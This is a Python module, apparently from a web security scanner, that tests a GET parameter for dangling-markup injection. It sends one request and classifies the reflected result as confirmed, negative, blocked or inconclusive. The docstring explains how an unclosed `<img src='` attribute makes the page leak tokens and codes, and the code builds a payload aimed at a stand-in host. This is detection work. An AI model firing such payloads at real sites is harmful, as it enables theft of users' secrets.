"""Markup that opens a tag and never closes it, so the page is swallowed.

A dangling-markup injection needs no script: ``"><img src='//host/`` starts an
attribute value that runs to the next quote, and everything the page prints
after the injection point — a token, an address, a one-time code — becomes part
of that URL.  The browser then requests it.

The probe injects one marker and reads the served HTML:

* the marker is absent or encoded -> ``negative`` (nothing to swallow);
* the marker is raw and the attribute closes immediately -> ``negative``;
* the marker is raw and the attribute runs for hundreds of characters, or to
  the end of the document -> ``confirmed``: the rest of the page is inside the
  attribute.

GET only, one request, no callback host is contacted.
"""
from __future__ import annotations

import uuid
import urllib.parse

from app.capabilities.base import Context, Result, text

NAME = "dangling_markup_probe"
CATEGORY = "CLIENT"
MODE = "probe"

OPEN = "<img src='"
SWALLOW_MIN = 200


def _endpoint(ctx: Context) -> tuple[str, str]:
    routes = ctx.profile.get("routes") or {}
    spec = routes.get("dangling")
    if isinstance(spec, dict):
        return str(spec.get("path") or ""), str(spec.get("param") or "")
    if isinstance(spec, str) and spec:
        return spec, ctx.field("param", "q")
    for row in ctx.routes:
        if str(row.get("method") or "GET").upper() != "GET":
            continue
        path = str(row.get("path") or row.get("route") or "")
        if path and "{" not in path:
            return path, ctx.field("param", "q")
    return "", ""


def run(ctx: Context) -> list[Result]:
    path, param = _endpoint(ctx)
    if not path or not param:
        return [Result(
            NAME, CATEGORY, "blocked",
            "No GET endpoint and parameter are available for the injection",
            "profile.routes.dangling {path, param} or one discovered GET route "
            "plus profile.fields.param is required")]
    token = "udjat" + uuid.uuid4().hex[:10]
    payload = f'{token}">{OPEN}//udjat.invalid/{token}'
    url = ctx.url(path)
    separator = "&" if "?" in url else "?"
    probe_url = f"{url}{separator}{param}={urllib.parse.quote(payload, safe='')}"
    response = ctx.get(probe_url)
    status = int(response.get("status") or 0)
    if status == 0:
        return [Result(
            NAME, CATEGORY, "blocked",
            "The endpoint could not be reached",
            f"{path}: {response.get('error') or 'no response'}", url=url)]
    body = text(response)
    ctype = str((response.get("headers") or {}).get("content-type", ""))
    index = body.find(token)
    if index < 0:
        return [Result(
            NAME, CATEGORY, "negative",
            "The marker never reached the response",
            f"{path}: status={status}, token_absent, content-type={ctype or '-'}",
            url=url, status=status)]
    raw_tag = body.find(OPEN, index)
    encoded = body.find("&lt;img", index)
    if raw_tag < 0:
        if encoded >= 0:
            return [Result(
                NAME, CATEGORY, "negative",
                "The tag is HTML-encoded, so no attribute can start",
                f"{path}: status={status}, marker at {index}, encoded at "
                f"{encoded}, content-type={ctype or '-'}", url=url, status=status)]
        return [Result(
            NAME, CATEGORY, "inconclusive",
            "The marker is reflected, but no tag was found after it",
            f"{path}: status={status}, marker at {index}, content-type={ctype or '-'}",
            url=url, status=status)]
    after = body[raw_tag + len(OPEN):]
    close = after.find("'")
    swallowed = close < 0 or close > SWALLOW_MIN
    evidence = (f"{path}: status={status}, marker at {index}, tag at {raw_tag}, "
                f"attribute_close={close if close >= 0 else 'none'}, "
                f"swallowed_chars={close if close >= 0 else len(after)}")
    if swallowed:
        return [Result(
            NAME, CATEGORY, "confirmed",
            "The injected attribute swallows the content that follows it",
            evidence + "; everything printed after the injection point becomes "
            "part of the attribute value and is sent to the host in it",
            url=probe_url, status=status,
            raw={"swallowed_chars": close if close >= 0 else len(after)})]
    return [Result(
        NAME, CATEGORY, "negative",
        "The attribute closes immediately, so nothing is swallowed",
        evidence, url=probe_url, status=status)]
